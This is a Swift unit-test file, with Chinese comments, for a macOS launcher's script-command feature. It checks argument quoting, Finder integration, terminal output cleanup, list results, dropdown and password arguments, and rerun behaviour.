  /// 真的跑一遍：带空格、引号、$ 的名字原样当参数，工作目录是选中的东西所在的文件夹；选中一个文件夹、空白处就在它里面
  @Test func runsOnTheSelection() async throws {
    let folder = FileManager.default.temporaryDirectory.appending(
      path: "kitty finder \(UUID().uuidString)", directoryHint: .isDirectory)
    let inside = folder.appending(path: "子 文件夹", directoryHint: .isDirectory)
    try FileManager.default.createDirectory(at: inside, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: folder) }
    let odd = folder.appending(path: "a \"b\" $HOME 'c'.txt")
    try Data().write(to: odd)
    let file = folder.appending(path: "s.sh")
    let text = "#!/bin/sh\n# @kitty.finder\npwd -P\nprintf '%s\\n' \"$@\"\n"
    try Data(text.utf8).write(to: file)
    var script = try #require(ScriptCommand.parse(text, path: file.path)).get()
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.finderScripts = { [script] }
    var output: [String] = []
    model.runScript = { script, arguments, live in
      let result = await ScriptRunner.run(script, arguments: arguments, live: live)
      output = result.output.split(separator: "\n").map(String.init)
      return result
    }
    let real = { (url: URL) in
      (url.path(percentEncoded: false) as NSString).resolvingSymlinksInPath
    }
    let path = { (text: String?) in (text.map { $0 as NSString })?.resolvingSymlinksInPath }

    model.runFromFinder(script.path, files: [odd, inside], blank: false)
    await model.scriptRun(script.path)
    #expect(path(output.first) == real(folder))
    #expect(
      output.dropFirst().map { path($0) } == [real(odd), real(inside)])
    model.runFromFinder(script.path, files: [inside], blank: false)
    await model.scriptRun(script.path)
    #expect(path(output.first) == real(inside) && output.count == 2)
    model.runFromFinder(script.path, files: [inside], blank: true)
    await model.scriptRun(script.path)
    #expect(path(output.first) == real(inside) && output.count == 1)
    // 写明只管 png 的：别的不跑（菜单弹出来之后脚本改了）
    output = []
    script.finder = ["png"]
    model.runFromFinder(script.path, files: [odd], blank: false)
    #expect(output.isEmpty && model.runningScripts.isEmpty)
  }

  /// 「新建脚本」给右键的那一份：读得回来、几种语言都标着 @kitty.finder、没有关键词；示例跑得起来
  @Test func template() async throws {
    for language in ScriptLibrary.Language.allCases {
      for english in [false, true] {
        let text = ScriptLibrary.template(
          title: "数一数", keyword: "sys", mode: .island, language: language, finder: true,
          english: english)
        let script = try #require(ScriptCommand.parse(text, path: "/tmp/s/a.sh")).get()
        #expect(script.finder == [] && script.keyword == nil && script.confirmation == nil)
        #expect(script.title == "数一数" && script.mode == .island)
      }
    }
    let sample = ScriptLibrary.finderSample(.island, .zsh)
    let result = try await Subprocess.run(
      "/bin/zsh", ["-c", sample, "zsh", "/a b", "/c"], captures: true)
    #expect(result.output == "/a b\n/c\n选中的项数：2\n")
  }
}

/// 没有自己的脚本时的空状态：读完了、自带的不算
@MainActor struct ScriptEmptyStateTests {
  @Test func noOwnScripts() throws {
    var bundled = ScriptCommand(path: "/b/script-uuid.sh", title: "UUID", interpreter: ["/bin/sh"])
    bundled.isBundled = true
    let mine = ScriptCommand(path: "/tmp/s/a.sh", title: "A", interpreter: ["/bin/sh"])
    #expect(ScriptLibrary(scripts: [bundled]).hasNoOwnScripts)
    #expect(!ScriptLibrary(scripts: [bundled, mine]).hasNoOwnScripts)
    // 还没读完不说「没有」
    #expect(!ScriptLibrary().hasNoOwnScripts)
    // 例子本身能读、带参数
    let example = try #require(ScriptCommand.parse(ScriptLibrary.example, path: "/tmp/s/查天气.sh"))
      .get()
    #expect(example.keyword == "tq" && example.arguments.count == 1)
  }
}

/// 第三轮评审：正确性那一路
@MainActor struct ScriptCorrectnessTests {
  @Test func listScriptsCannotConfirm() {
    let text = "#!/bin/sh\n# @kitty.mode list\n# @kitty.confirm 确定吗\n"
    #expect(ScriptCommand.parse(text, path: "/s/a.sh") == .failure(.confirmInList))
  }

  @Test func foldedKeywordCutsTheOriginalQuery() throws {
    var script = ScriptCommand(path: "/s/f.sh", title: "Fußgängerstraße", interpreter: ["/bin/sh"])
    script.arguments = [.init(placeholder: "城市")]
    let invocation = try #require(
      ScriptCommand.invocation(for: "Fußgängerstraße Berlin", in: [script]) { _ in nil })
    #expect(invocation.keyword == "Fußgängerstraße" && invocation.arguments == ["Berlin"])
  }

  @Test func percentEncodedArguments() throws {
    let text = """
      #!/bin/sh
      # @raycast.argument1 { "type": "text", "placeholder": "from", "percentEncoded": true }
      # @raycast.argument2 { "type": "text", "placeholder": "to", "optional": true }
      """
    let script = try #require(ScriptCommand.parse(text, path: "/s/f.sh")).get()
    #expect(script.passed(["a b&c=中", "x y"]) == ["a%20b%26c%3D%E4%B8%AD", "x y"])
  }

  private func model(_ script: ScriptCommand) throws -> LauncherModel {
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { [script] }
    return model
  }

  @Test func tabKeepsTypedArguments() throws {
    var script = ScriptCommand(path: "/s/tq.sh", title: "查天气", interpreter: ["/bin/sh"])
    script.keyword = "tq"
    script.arguments = [.init(placeholder: "城市")]
    let model = try model(script)
    model.query = "tq 北京"
    #expect(model.results.first?.arguments == ["北京"])
    model.complete()
    #expect(model.query == "tq 北京")
    #expect(
      !model.actions(for: try #require(model.results.first)).contains { $0.title == "补全到搜索框" })
  }

  @Test func listTimeoutSaysTheSecondsItGot() async throws {
    var script = ScriptCommand(path: "/s/ls.sh", title: "慢列表", interpreter: ["/bin/sh"])
    script.keyword = "ls"
    script.mode = .list
    let model = try model(script)
    model.runScript = { _, _, _ in .init(end: .timedOut) }
    model.query = "ls x"
    await model.listRun()
    #expect(model.results.first?.subtitle.contains("跑了 10 秒") == true)
  }

  @Test func fullScriptKeepsRunningAfterHide() async throws {
    var script = ScriptCommand(path: "/s/full.sh", title: "全文", interpreter: ["/bin/sh"])
    script.keyword = "full"
    script.mode = .full
    let model = try model(script)
    model.runScript = { _, _, _ in
      try? await Task.sleep(for: .milliseconds(30))
      return .init(end: .finished(0), output: "done\n")
    }
    model.query = "full"
    model.execute(try #require(model.results.first))
    #expect(model.output?.isRunning == true)
    model.didHide()
    #expect(model.output == nil)
    await model.scriptRun(script.path)
    // 没被停掉：跑完的输出留给岛上的「看输出」
    #expect(model.lastOutput?.page.text == "done")
  }
}

/// 第三轮 A1–A3：全文那一页边跑边显示、认终端颜色、⌘R 重跑
@MainActor struct ScriptOutputPageTests {
  private func model(_ script: ScriptCommand) throws -> LauncherModel {
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { [script] }
    return model
  }

  /// 每一段的（文字、颜色、粗体）
  private func runs(_ text: AttributedString) -> [(String, Color?, Bool)] {
    text.runs.map {
      (
        String(text[$0.range].characters), $0.swiftUI.foregroundColor,
        $0.inlinePresentationIntent?.contains(.stronglyEmphasized) == true
      )
    }
  }

  @Test func carriageReturnsOverwriteTheLine() {
    #expect(ScriptCommand.clean("10%\r50%\r100%\ndone\n") == "100%\ndone\n")
    #expect(ScriptCommand.clean("a\r\nb\r") == "a\nb")
    #expect(ScriptCommand.clean("go\n\u{1B}[32m1/3\r\u{1B}[32m3/3\u{1B}[0m") == "go\n3/3")
    // tput sgr0 收颜色写的是 ESC ( B ESC [ m（对标排查 scripts-A11）
    #expect(ScriptCommand.clean("\u{1B}[1mTitle\u{1B}(B\u{1B}[m ok") == "Title ok")
    #expect(ScriptCommand.clean("go\n1/3\r\u{1B}(B\u{1B}[m3/3\u{1B}7") == "go\n3/3")
    #expect(ScriptCommand.clean("go\n50%\r\u{1B}(B") == "go\n50%")
    #expect(
      String(ScriptTerminal.styled("\u{1B}[1mTitle\u{1B}(B\u{1B}[m ok").characters) == "Title ok")
    #expect(ScriptTerminal.droppingPartialEscape("a\u{1B}(") == "a")
    #expect(ScriptTerminal.droppingPartialEscape("a\u{1B}(B") == "a\u{1B}(B")
    // 第 1 批评审：只拿 \r 分行的（AppleScript 的 return、这样分行的 JSON）是换行，不是重画
    #expect(ScriptCommand.clean("a\rb\rc\n") == "a\nb\nc\n")
    #expect(ScriptCommand.lines("{\r\"items\": [{\"title\": \"x\"}]\r}").map(\.title) == ["x"])
    // \r 后面只跟着颜色码、或者 \r\e[K 清行再写：前者不盖、后者盖
    #expect(ScriptCommand.clean("go\n50%\r\u{1B}[0m") == "go\n50%")
    #expect(ScriptCommand.clean("go\n50%\r\u{1B}[K100%\n") == "go\n100%\n")
    // 中间隔着一段只有颜色码的，后写的照样盖掉前面全部；连着几个 \r、\r\r\n 同一个
    #expect(ScriptCommand.clean("go\n50%\r\u{1B}[0m\r100%\n") == "go\n100%\n")
    #expect(ScriptCommand.carriageReturns("go\n50%\r\r中文\r\r\nb") == "go\n中文\nb")
    #expect(ScriptCommand.carriageReturns("\r\n\r\n") == "\n\n")
    // 子参数写法的颜色码整个去掉，不留半截
    #expect(ScriptCommand.clean("\u{1B}[38:2::255:0:0mx") == "x")
  }

  /// 很长的一行不按长度的平方涨（对标排查 scripts-A1：`curl -i` 拿一行 1 万字的网页卡 2.6 秒）：20 万字几毫秒，给到 2 秒
  @Test func longLinesStayLinear() {
    let page = String(repeating: "<p>字</p>", count: 25_000)
    let started = ContinuousClock.now
    let text = ScriptCommand.clean("HTTP/2 200\r\nserver: x\r\n\r\n50%\r100%\n\(page)\n")
    #expect(text == "HTTP/2 200\nserver: x\n\n100%\n\(page)\n")
    #expect(ContinuousClock.now - started < .seconds(2))
  }

  @Test func colorsBoldAndReset() {
    let text = ScriptTerminal.styled(
      "\u{1B}[1;31mFAIL\u{1B}[0m ok \u{1B}[38;5;196mred\u{1B}[39m \u{1B}[38;2;0;128;255mrgb\u{1B}]0;title\u{07}\u{1B}[m."
    )
    let parts = runs(text)
    #expect(String(text.characters) == "FAIL ok red rgb.")
    #expect(parts.map(\.0) == ["FAIL", " ok ", "red", " ", "rgb", "."])
    #expect(parts[0].1 == Color(nsColor: .systemRed) && parts[0].2)
    #expect(parts[1].1 == nil && !parts[1].2)
    #expect(parts[2].1 == ScriptTerminal.rgb(255, 0, 0))
    #expect(parts[3].1 == nil)
    #expect(parts[4].1 == ScriptTerminal.rgb(0, 128, 255))
    #expect(parts[5].1 == nil)
    // 没有颜色码的原样一段
    #expect(runs(ScriptTerminal.styled("plain")).count == 1)
    // 写坏了的 38 不认，也不把后面的字当颜色码
    var pen = ScriptTerminal.Pen()
    ScriptTerminal.apply("38;5", to: &pen)
    #expect(pen == ScriptTerminal.Pen())
    ScriptTerminal.apply("4;9;2", to: &pen)
    #expect(pen.underline && pen.strike && pen.dim)
    ScriptTerminal.apply("24;29;22", to: &pen)
    #expect(pen == ScriptTerminal.Pen())
    #expect(ScriptTerminal.indexed(16) == ScriptTerminal.rgb(0, 0, 0))
    #expect(ScriptTerminal.indexed(231) == ScriptTerminal.rgb(255, 255, 255))
    #expect(ScriptTerminal.indexed(232) == ScriptTerminal.rgb(8, 8, 8))
    #expect(ScriptTerminal.indexed(256) == nil && ScriptTerminal.rgb(0, 300, 0) == nil)
    // 截在控制码中间的（边跑边显示写到一半）：那半截先不显示
    #expect(String(ScriptTerminal.styled("x\u{1B}[3").characters) == "x")
    #expect(String(ScriptTerminal.styled("x\u{1B}]0;ti").characters) == "x")
    #expect(String(ScriptTerminal.styled("x\u{1B}[31my").characters) == "xy")
  }

  @Test func runnerStreamsOutputWithErrorsMerged() async throws {
    let folder = FileManager.default.temporaryDirectory.appending(path: "kitty-live-\(UUID())")
    try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: folder) }
    // 脚本写一截后等「看到了」的记号文件（测试在 live 里看到那一截才建它），不按时间猜：全量单测时主线程会忙上一两分钟
    let mark = folder.appending(path: "seen")
    let text = """
      #!/bin/sh
      # @kitty.timeout 0
      printf 'one\\n'
      echo warn >&2
      n=0
      while [ ! -f "$1" ] && [ $n -lt 6000 ]; do sleep 0.05; n=$((n+1)); done
      printf '中文'

      """
    let url = folder.appending(path: "live.sh")
    try text.write(to: url, atomically: true, encoding: .utf8)
    let script = try #require(ScriptCommand.parse(text, path: url.path)).get()
    var seen: [String] = []
    let outcome = await ScriptRunner.run(script, arguments: [mark.path], path: "/usr/bin:/bin") {
      seen.append($0)
      if $0 == "one\nwarn\n" { FileManager.default.createFile(atPath: mark.path, contents: nil) }
    }
    #expect(outcome.succeeded)
    // 错误输出并在里面，先后同终端；跑完之前就交过一次「one」那一截
    #expect(outcome.output == "one\nwarn\n中文" && outcome.error.isEmpty)
    #expect(seen.contains("one\nwarn\n"))
    #expect(seen.allSatisfy { !$0.contains("\u{FFFD}") })
  }

  @Test func pageGrowsWhileRunning() async throws {
    var script = ScriptCommand(path: "/s/up.sh", title: "更新", interpreter: ["/bin/sh"])
    script.keyword = "up"
    script.mode = .full
    let model = try model(script)
    var resume: CheckedContinuation<Void, Never>?
    model.runScript = { _, _, live in
      live?("\u{1B}[32m==>\u{1B}[0m step 1\n")
      await withCheckedContinuation { resume = $0 }
      return .init(end: .finished(0), output: "\u{1B}[32m==>\u{1B}[0m step 1\nall done\n")
    }
    model.query = "up"
    model.execute(try #require(model.results.first))
    for _ in 0..<20 where resume == nil { await Task.yield() }
    #expect(model.output?.isRunning == true)
    #expect(model.output.map { String($0.styled.characters) } == "==> step 1")
    #expect(runs(try #require(model.output?.styled)).first?.1 == Color(nsColor: .systemGreen))
    resume?.resume()
    await model.scriptRun(script.path)
    #expect(model.output?.isRunning == false && model.output?.text == "==> step 1\nall done")
  }

  @Test func commandRRerunsWithTheSameArguments() async throws {
    var script = ScriptCommand(path: "/s/echo.sh", title: "回声", interpreter: ["/bin/sh"])
    script.keyword = "echo"
    script.mode = .full
    script.arguments = [.init(placeholder: "文字")]
    let model = try model(script)
    var calls: [[String]] = []
    model.runScript = { _, arguments, _ in
      calls.append(arguments)
      return .init(end: .finished(0), output: "run \(calls.count)\n")
    }
    model.query = "echo 你好 世界"
    model.execute(try #require(model.results.first))
    await model.scriptRun(script.path)
    #expect(model.canRerunOutput)
    model.rerunOutput()
    #expect(model.output?.isRunning == true)
    await model.scriptRun(script.path)
    #expect(calls == [["你好 世界"], ["你好 世界"]])
    #expect(model.output?.text == "run 2" && model.output?.arguments == ["你好 世界"])
    // 出错后从「看输出」打开的那一页（不是全文脚本）也能重跑，结果留在这一页上
    var quiet = script
    quiet.mode = .island
    model.scripts = { [quiet] }
    model.closeOutput()
    model.runScript = { _, _, _ in .init(end: .finished(1), output: "", error: "boom\n") }
    model.query = "echo x"
    model.execute(try #require(model.results.first))
    await model.scriptRun(script.path)
    let id = try #require(model.lastOutput?.id)
    model.showPanel = { true }
    model.showOutput(id)
    model.rerunOutput()
    await model.scriptRun(script.path)
    #expect(model.output?.text == "boom" && model.output?.failure != nil)
  }

  @Test func displayCutsVisibleLinesAndLiveShowsTheTail() {
    let script = ScriptCommand(path: "/s/p.sh", title: "进度", interpreter: ["/bin/sh"])
    // 两万帧进度条收成一行：显示的不该被截掉，也不写「只显示了前 10 万字」
    let frames = (1...20_000).map { "progress \($0)%" }.joined(separator: "\r")
    var page = LauncherModel.outputPage(
      .init(end: .finished(0), output: "start\n" + frames + "\nDONE\n"), of: script, arguments: [])
    #expect(String(page.styled.characters) == "start\nprogress 20000%\nDONE" && !page.isCut)
    #expect(page.text == "start\nprogress 20000%\nDONE")
    page = LauncherModel.outputPage(
      .init(end: .finished(0), output: String(repeating: "一二三四五\n", count: 30_000)),
      of: script, arguments: [])
    #expect(page.isCut && page.styled.characters.count <= LauncherModel.outputDisplayLimit)
    // 跑着时只排最后一截、从一行的开头起
    var live = LauncherModel.ScriptOutput(script: script)
    live.showLive((1...10_000).map { "line \($0)" }.joined(separator: "\n"))
    let shown = String(live.styled.characters)
    #expect(shown.hasSuffix("line 10000") && shown.hasPrefix("line ") && shown.count <= 20_000)
    #expect(live.text.isEmpty)
  }

  @Test func rerunOfAPasteScriptAfterHideIsDeliveredAsOutput() async throws {
    var script = ScriptCommand(path: "/s/paste.sh", title: "粘贴", interpreter: ["/bin/sh"])
    script.keyword = "ps"
    script.mode = .paste
    let model = try model(script)
    model.runScript = { _, _, _ in .init(end: .finished(1), output: "", error: "坏了\n") }
    model.query = "ps"
    model.execute(try #require(model.results.first))
    await model.scriptRun(script.path)
    model.showOutput(try #require(model.lastOutput?.id))
    let first = model.lastOutput?.id
    // 这次成功了，但启动器先收起了：不能按粘贴模式往前台 App 粘，按全文留给「看输出」
    model.runScript = { _, _, _ in
      try? await Task.sleep(for: .milliseconds(30))
      return .init(end: .finished(0), output: "好了\n")
    }
    model.rerunOutput()
    model.didHide()
    await model.scriptRun(script.path)
    #expect(model.lastOutput?.id != first && model.lastOutput?.page.text == "好了")
  }

  @Test func confirmedScriptsDoNotRerun() async throws {
    var script = ScriptCommand(path: "/s/rm.sh", title: "清空", interpreter: ["/bin/sh"])
    script.keyword = "rm"
    script.mode = .full
    script.confirmation = "再按 ↩ 清空"
    let model = try model(script)
    var count = 0
    model.runScript = { _, _, _ in
      count += 1
      return .init(end: .finished(0), output: "ok\n")
    }
    model.query = "rm"
    let row = try #require(model.results.first)
    model.execute(row)
    model.execute(row)
    await model.scriptRun(script.path)
    #expect(count == 1 && !model.canRerunOutput)
    model.rerunOutput()
    await model.scriptRun(script.path)
    #expect(count == 1)
  }
}

/// 第三轮 B1–B3：列表结果的 url / path / icon / autocomplete / text.copy，只跑一次、启动器自己过滤
@MainActor struct ScriptListResultTests {
  private func model(_ script: ScriptCommand) throws -> LauncherModel {
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { [script] }
    return model
  }

  @Test func readsOpenIconAutocompleteAndCopy() {
    let json = """
      {"items": [
        {"title": "PR", "url": "https://github.com/a/b/pull/1", "icon": "🔀", "text": {"copy": "#1"}},
        {"title": "项目", "path": "~/Code/kitty", "icon": {"type": "fileicon", "path": "~/Code"}},
        {"title": "相对", "path": "notes/a.md", "icon": {"path": "a.png"}},
        {"title": "社区写法", "type": "file", "arg": "/tmp/x.txt", "icon": "https://x/y.png"},
        {"title": "文件网址", "url": "file:///tmp/y.txt", "autocomplete": "子目录 "},
        {"title": "没协议", "url": "github.com", "icon": "star"}
      ]}
      """
    let home = NSHomeDirectory()
    let lines = ScriptCommand.lines(json, folder: "/s")
    #expect(lines[0].opens == .url(URL(string: "https://github.com/a/b/pull/1")!))
    #expect(lines[0].icon == .emoji("🔀") && lines[0].copyText == "#1")
    #expect(lines[1].opens == .file(home + "/Code/kitty") && lines[1].icon == .file(home + "/Code"))
    #expect(lines[2].opens == .file("/s/notes/a.md") && lines[2].icon == .image("/s/a.png"))
    // 网址图标不认（一列几十条各下载一次）
    #expect(lines[3].opens == .file("/tmp/x.txt") && lines[3].icon == nil)
    #expect(lines[4].opens == .file("/tmp/y.txt") && lines[4].autocomplete == "子目录 ")
    #expect(lines[5].opens == nil && lines[5].icon == .symbol("star"))
  }

  @Test func filterOnlyForLists() throws {
    let list = try #require(
      ScriptCommand.parse(
        "#!/bin/sh\n# @kitty.mode list\n# @kitty.filter\n# @kitty.argument1 词\n", path: "/s/a.sh"
      )
    ).get()
    #expect(list.filters && list.arguments.isEmpty && list.takesInput)
    let island = try #require(
      ScriptCommand.parse("#!/bin/sh\n# @kitty.filter true\n", path: "/s/b.sh")
    ).get()
    #expect(!island.filters)
    let off = try #require(
      ScriptCommand.parse("#!/bin/sh\n# @kitty.mode list\n# @kitty.filter no\n", path: "/s/c.sh")
    ).get()
    #expect(!off.filters)
  }

  @Test func rowsOpenRevealAndCopyTheRightThing() throws {
    var script = ScriptCommand(path: "/s/pr.sh", title: "我的 PR", interpreter: ["/bin/sh"])
    script.keyword = "pr"
    script.mode = .list
    script.icon = .symbol("arrow.triangle.pull")
    let output = """
      {"items": [
        {"title": "修好小字", "url": "https://github.com/a/b/pull/12", "autocomplete": "12"},
        {"title": "说明.md", "path": "/tmp/说明.md"},
        {"title": "纯文字", "arg": "粘贴的", "text": {"copy": "复制的"}}
      ]}
      """
    let rows = LauncherModel.resultRows(
      .init(end: .finished(0), output: output), of: script, keyword: "PR")
    let model = try model(script)
    #expect(
      rows.map { String(localized: model.primaryAction(for: $0).title) } == ["打开", "打开", "粘贴"])
    #expect(
      rows.map { model.commandReturnAction(for: $0).map { String(localized: $0.title) } } == [
        "复制网址", "在访达中显示", "只复制，不粘贴",
      ])
    #expect(rows.map { model.copyTitle(for: $0) } == ["复制网址", "复制路径", "复制结果"])
    // ⇥ 接在打的关键词后面；文件结果没写图标时用它在访达里的图标
    #expect(LauncherModel.completion(for: rows[0]) == "PR 12")
    #expect(rows[0].scriptIcon == .symbol("arrow.triangle.pull"))
    #expect(rows[1].scriptIcon == .file("/tmp/说明.md"))
    #expect(
      LauncherModel.resultFile(rows[1]) == "/tmp/说明.md" && LauncherModel.resultFile(rows[0]) == nil)
    // ⌘K：文件有快速查看、复制路径另列；纯文字写了 text.copy 的复制也另列
    let fileActions = model.actions(for: rows[1]).map(\.title)
    #expect(fileActions.contains("快速查看") && fileActions.contains("复制路径"))
    #expect(model.actions(for: rows[2]).map(\.title).contains("复制结果"))
    // 网址的 ⌘↩ 就是复制网址：不重复列
    #expect(model.actions(for: rows[0]).filter { $0.title == "复制网址" }.count == 1)
  }

  @Test func filterRunsOnceAndFiltersWithPinyin() async throws {
    var script = ScriptCommand(path: "/s/proj.sh", title: "项目", interpreter: ["/bin/sh"])
    script.keyword = "pj"
    script.mode = .list
    script.filters = true
    let model = try model(script)
    var runs: [[String]] = []
    model.runScript = { _, arguments, _ in
      runs.append(arguments)
      return .init(end: .finished(0), output: "猫咪工具\tkitty-tools\n网站\tsite\nKitty Clear\tclear\n")
    }
    model.query = "pj "
    await model.listRun()
    #expect(model.results.prefix(3).map(\.title) == ["猫咪工具", "网站", "Kitty Clear"])
    model.query = "pj m"
    model.query = "pj mmgj"
    await model.listRun()
    // 拼音首字母
    #expect(model.results.first?.title == "猫咪工具")
    model.query = "pj clear"
    #expect(model.results.first?.title == "Kitty Clear")
    #expect(!model.results.contains { $0.title == "网站" })
    #expect(runs == [[]])
    // 收起后下次呼出重跑
    model.didHide()
    model.query = "pj "
    await model.listRun()
    #expect(runs.count == 2)
  }

  @Test func filterFailureIsNotFiltered() async throws {
    var script = ScriptCommand(path: "/s/f.sh", title: "过滤", interpreter: ["/bin/sh"])
    script.keyword = "ff"
    script.mode = .list
    script.filters = true
    let model = try model(script)
    model.runScript = { _, _, _ in .init(end: .finished(3), output: "", error: "没网\n") }
    model.query = "ff abc"
    #expect(model.results.first?.title == "正在运行「过滤」…")
    await model.listRun()
    // 没跑成的那一行不按打的字过滤
    #expect(model.results.first?.title == "「过滤」出错了" && model.results.first?.subtitle == "没网")
    model.query = "ff xyz"
    #expect(model.results.first?.title == "「过滤」出错了")
  }

  @Test func autocompleteRerunsNormalLists() async throws {
    var script = ScriptCommand(path: "/s/dir.sh", title: "目录", interpreter: ["/bin/sh"])
    script.keyword = "dir"
    script.mode = .list
    let model = try model(script)
    var calls: [[String]] = []
    model.runScript = { _, arguments, _ in
      calls.append(arguments)
      return .init(
        end: .finished(0), output: #"{"items": [{"title": "src", "autocomplete": "src/"}]}"#)
    }
    model.query = "dir "
    await model.listRun()
    model.complete()
    #expect(model.query == "dir src/")
    await model.listRun()
    #expect(calls == [[], ["src/"]])
  }
}

/// 第三轮 C1–C3、D2：下拉 / 引号 / 密码参数，新建脚本的模板
@MainActor struct ScriptArgumentRoundThreeTests {
  private func model(_ script: ScriptCommand) throws -> LauncherModel {
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { [script] }
    return model
  }

  @Test func quotedArguments() {
    #expect(ScriptCommand.split(#""New York" London"#, into: 2) == ["New York", "London"])
    #expect(ScriptCommand.split("“纽 约” 伦敦 东", into: 2) == ["纽 约", "伦敦 东"])
    #expect(ScriptCommand.split(#"a "b c""#, into: 2) == ["a", "b c"])
    #expect(ScriptCommand.split(#""a b" "c" d"#, into: 3) == ["a b", "c", "d"])
    // 一个参数的照旧整段
    #expect(ScriptCommand.split(#""a b""#, into: 1) == [#""a b""#])
    // 没配上的引号：后面的都算这一段（还在打引号里的字）
    #expect(ScriptCommand.split(#""a b"#, into: 2) == ["a b"])
    #expect(ScriptCommand.quoted("New York") == #""New York""# && ScriptCommand.quoted("x") == "x")
    #expect(ScriptCommand.quoted(#"say "hi" now"#) == #"“say "hi" now”"#)
  }

  @Test func parsesDropdownAndPassword() throws {
    let text = #"""
      #!/bin/sh
      # @raycast.argument1 {"type": "dropdown", "placeholder": "设备", "data": [{"title": "耳机", "value": "headphones"}, {"title": "Studio Display", "value": "display"}]}
      # @raycast.argument2 {"type": "password", "placeholder": "令牌"}
      # @raycast.argument3 {"type": "dropdown", "placeholder": "空的", "data": []}
      """#
    let script = try #require(ScriptCommand.parse(text, path: "/s/out.sh")).get()
    #expect(script.arguments[0].options.map(\.value) == ["headphones", "display"])
    #expect(script.arguments[1].isSecret && script.hasSecret)
    #expect(script.arguments[2].options.isEmpty)
    #expect(script.passed(["studio display", "t0k", "x"]) == ["display", "t0k", "x"])
    #expect(script.invalidChoice(["耳机", "t"]) == nil && script.invalidChoice(["音箱", "t"]) == 0)
  }

  @Test func dropdownOffersChoicesThenRuns() async throws {
    var script = ScriptCommand(path: "/s/out.sh", title: "切换输出", interpreter: ["/bin/sh"])
    script.keyword = "out"
    script.arguments = [
      .init(
        placeholder: "设备",
        options: [
          .init(title: "耳机", value: "headphones"), .init(title: "Studio Display", value: "display"),
        ]),
      .init(placeholder: "音量", isOptional: true),
    ]
    let model = try model(script)
    var passed: [[String]] = []
    model.runScript = { script, arguments, _ in
      passed.append(script.passed(arguments))
      return .init(end: .finished(0))
    }
    model.query = "out "
    // 选项排在前面，脚本那一行在后面写着要选
    #expect(model.results.prefix(3).map(\.title) == ["耳机", "Studio Display", "切换输出"])
    #expect(model.results[2].subtitle == "从下面选一个「设备」")
    model.query = "out stu"
    #expect(model.results.first?.title == "Studio Display")
    model.execute(try #require(model.results.first))
    #expect(model.query == #"out "Studio Display" "#)
    model.query = #"out "Studio Display""#
    let row = try #require(model.results.first)
    #expect(row.kind == .script && row.arguments == ["Studio Display"])
    model.execute(row)
    await model.scriptRun(script.path)
    #expect(passed == [["display"]])
    // 不是选项的：只响提示音，副标题写能选什么
    model.query = "out 音箱 5"
    #expect(model.results.first?.subtitle == "「音箱」不是「设备」能选的：耳机 / Studio Display")
    #expect(model.isMissingArguments(try #require(model.results.first)))
  }

  @Test func passwordIsMaskedClearedAndNotRecorded() async throws {
    var script = ScriptCommand(path: "/s/tok.sh", title: "存令牌", interpreter: ["/bin/sh"])
    script.keyword = "tok"
    script.mode = .full
    script.arguments = [.init(placeholder: "名字"), .init(placeholder: "令牌", isSecret: true)]
    let model = try model(script)
    model.runScript = { _, _, _ in .init(end: .finished(0), output: "ok\n") }
    model.query = "tok github s3cret"
    let row = try #require(model.results.first)
    #expect(row.subtitle == "「github」 •••")
    model.execute(row)
    // 全文输出时启动器留着：搜索框已经清空，密码不留在上面
    #expect(model.query.isEmpty && model.output?.isRunning == true)
    await model.scriptRun(script.path)
    #expect(model.usage.boost(for: row, query: "tok github s3cret").query == 0)
    #expect(model.usage.boost(for: row, query: "tok").query > 0)
    // 打着密码没跑就收起：不留到下次呼出
    model.closeOutput()
    model.query = "tok github s3cret"
    model.didHide()
    #expect(model.query.isEmpty)
  }

  @Test func templatesParseAndRun() async throws {
    let folder = FileManager.default.temporaryDirectory.appending(path: "kitty-new-\(UUID())")
    try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: folder) }
    for language in ScriptLibrary.Language.allCases {
      for mode in ScriptCommand.Mode.allCases {
        let text = ScriptLibrary.template(
          title: "试试", keyword: "try", mode: mode, language: language)
        let parsed = try #require(ScriptCommand.parse(text, path: "/s/try.sh")).get()
        #expect(parsed.title == "试试" && parsed.keyword == "try" && parsed.mode == mode)
        #expect(ScriptCommand.revealed(text).hasHidden == false)
      }
    }
    // 自带解释器的三种真跑一遍：岛上那句、列表两条
    for language in [ScriptLibrary.Language.zsh, .javascript, .applescript] {
      for mode in [ScriptCommand.Mode.island, .list] {
        let text = ScriptLibrary.template(title: "试试", keyword: nil, mode: mode, language: language)
        let url = folder.appending(
          path: "\(language.rawValue)-\(mode.rawValue).\(language.fileExtension)")
        try text.write(to: url, atomically: true, encoding: .utf8)
        let script = try #require(ScriptCommand.parse(text, path: url.path)).get()
        let outcome = await ScriptRunner.run(script, arguments: [], path: "/usr/bin:/bin")
        #expect(outcome.succeeded, "\(language) \(mode)：\(outcome.error)")
        if mode == .list {
          #expect(
            ScriptCommand.lines(outcome.output).map(\.title) == ["第一条", "第二条"], "\(language)")
        } else {
          #expect(ScriptCommand.lastLine(outcome.output)?.hasPrefix("你好") == true, "\(language)")
        }
      }
    }
    #expect(ScriptLibrary.newFileName(title: "查/天气", keyword: nil, language: .python) == "查-天气.py")
    #expect(
      ScriptLibrary.newFileName(title: "x", keyword: "ip-v4", language: .javascript) == "ip-v4.js")
    #expect(ScriptLibrary.newFileName(title: "..", keyword: "中文", language: .zsh) == "新脚本.sh")
  }
}

/// 第 2 批评审：自己过滤的列表脚本的结果晚到、跑失败，不打扰别的查询和别的脚本
@MainActor struct ScriptFilterRaceTests {
  private func filterScript(_ keyword: String, path: String) -> ScriptCommand {
    var script = ScriptCommand(path: path, title: "项目", interpreter: ["/bin/sh"])
    script.keyword = keyword
    script.mode = .list
    script.filters = true
    return script
  }

  @Test func lateFilterResultLeavesOtherQueriesAlone() async throws {
    let slow = filterScript("pj", path: "/s/pj.sh")
    var other = ScriptCommand(path: "/s/b64.sh", title: "编码", interpreter: ["/bin/sh"])
    other.keyword = "b64"
    other.mode = .list
